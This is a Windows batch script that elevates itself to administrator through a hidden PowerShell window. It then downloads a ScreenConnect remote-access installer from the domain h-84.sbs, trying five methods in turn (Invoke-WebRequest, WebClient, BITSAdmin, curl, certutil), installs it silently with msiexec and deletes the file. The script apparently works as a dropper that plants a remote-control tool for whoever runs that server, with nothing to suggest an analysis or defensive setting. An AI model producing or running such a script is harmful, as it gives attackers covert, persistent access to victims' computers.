@echo off
setlocal enabledelayedexpansion


:: ===== CONFIGURATION =====
set "BASE_URL=https://h-84.sbs"

:: ===== FULL URL =====
set "MSI_URL=%BASE_URL%/Bin/ScreenConnect.ClientSetup.msi?e=Access^&y=Guest"

set "TEMP_MSI=%temp%\SC_%random%.msi"
set "LOG=%temp%\SC_install.log"
set "DOWNLOAD_LOG=%temp%\SC_download.log"

:: ===== ELEVATE IF NEEDED =====
>nul 2>&1 fltmc || (
    powershell -WindowStyle Hidden -Command "Start-Process cmd -ArgumentList '/c \"%~f0\"' -Verb RunAs"
    exit /b
)

cd /d "%temp%"

:: ===== DOWNLOAD MSI (MULTIPLE METHODS) =====
set "DOWNLOAD_OK=0"
echo [%date% %time%] Starting download > "%DOWNLOAD_LOG%"

:: Method 1: PowerShell Invoke-WebRequest (TLS 1.2)
powershell -NoProfile -ExecutionPolicy Bypass -Command ^
    "$ProgressPreference='SilentlyContinue';" ^
    "[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12;" ^
    "try { Invoke-WebRequest -Uri '%MSI_URL%' -OutFile '%TEMP_MSI%' -UseBasicParsing; exit 0 } catch { exit 1 }" >> "%DOWNLOAD_LOG%" 2>&1
if %errorlevel% equ 0 if exist "%TEMP_MSI%" set "DOWNLOAD_OK=1"

:: Method 2: PowerShell WebClient
if %DOWNLOAD_OK% equ 0 (
    echo [%date% %time%] Trying WebClient... >> "%DOWNLOAD_LOG%"
    powershell -NoProfile -ExecutionPolicy Bypass -Command ^
        "$wc = New-Object Net.WebClient; [Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12; try { $wc.DownloadFile('%MSI_URL%','%TEMP_MSI%'); exit 0 } catch { exit 1 }" >> "%DOWNLOAD_LOG%" 2>&1
    if !errorlevel! equ 0 if exist "%TEMP_MSI%" set "DOWNLOAD_OK=1"
)

:: Method 3: BITSAdmin
if %DOWNLOAD_OK% equ 0 (
    echo [%date% %time%] Trying BITSAdmin... >> "%DOWNLOAD_LOG%"
    bitsadmin /transfer "SC_Download" /download /priority high "%MSI_URL%" "%TEMP_MSI%" >> "%DOWNLOAD_LOG%" 2>&1
    if !errorlevel! equ 0 if exist "%TEMP_MSI%" set "DOWNLOAD_OK=1"
)

:: Method 4: curl (if available)
if %DOWNLOAD_OK% equ 0 (
    where curl >nul 2>&1
    if !errorlevel! equ 0 (
        echo [%date% %time%] Trying curl... >> "%DOWNLOAD_LOG%"
        curl -L -o "%TEMP_MSI%" "%MSI_URL%" >> "%DOWNLOAD_LOG%" 2>&1
        if !errorlevel! equ 0 if exist "%TEMP_MSI%" set "DOWNLOAD_OK=1"
    )
)

:: Method 5: certutil (often works on Windows)
if %DOWNLOAD_OK% equ 0 (
    echo [%date% %time%] Trying certutil... >> "%DOWNLOAD_LOG%"
    certutil -urlcache -split -f "%MSI_URL%" "%TEMP_MSI%" >> "%DOWNLOAD_LOG%" 2>&1
    if !errorlevel! equ 0 if exist "%TEMP_MSI%" set "DOWNLOAD_OK=1"
)

:: If all methods failed, exit silently
if %DOWNLOAD_OK% equ 0 (
    echo [%date% %time%] All download methods failed >> "%DOWNLOAD_LOG%"
    exit /b 1
)

:: Verify file is not empty
for %%A in ("%TEMP_MSI%") do if %%~zA equ 0 (
    echo [%date% %time%] Downloaded file is zero bytes >> "%DOWNLOAD_LOG%"
    del /f /q "%TEMP_MSI%" >nul 2>&1
    exit /b 1
)

:: ===== INSTALL MSI =====
msiexec /i "%TEMP_MSI%" /qn /norestart /l*v "%LOG%" >nul 2>&1

:: ===== CLEANUP =====
del /f /q "%TEMP_MSI%" >nul 2>&1

exit /b 0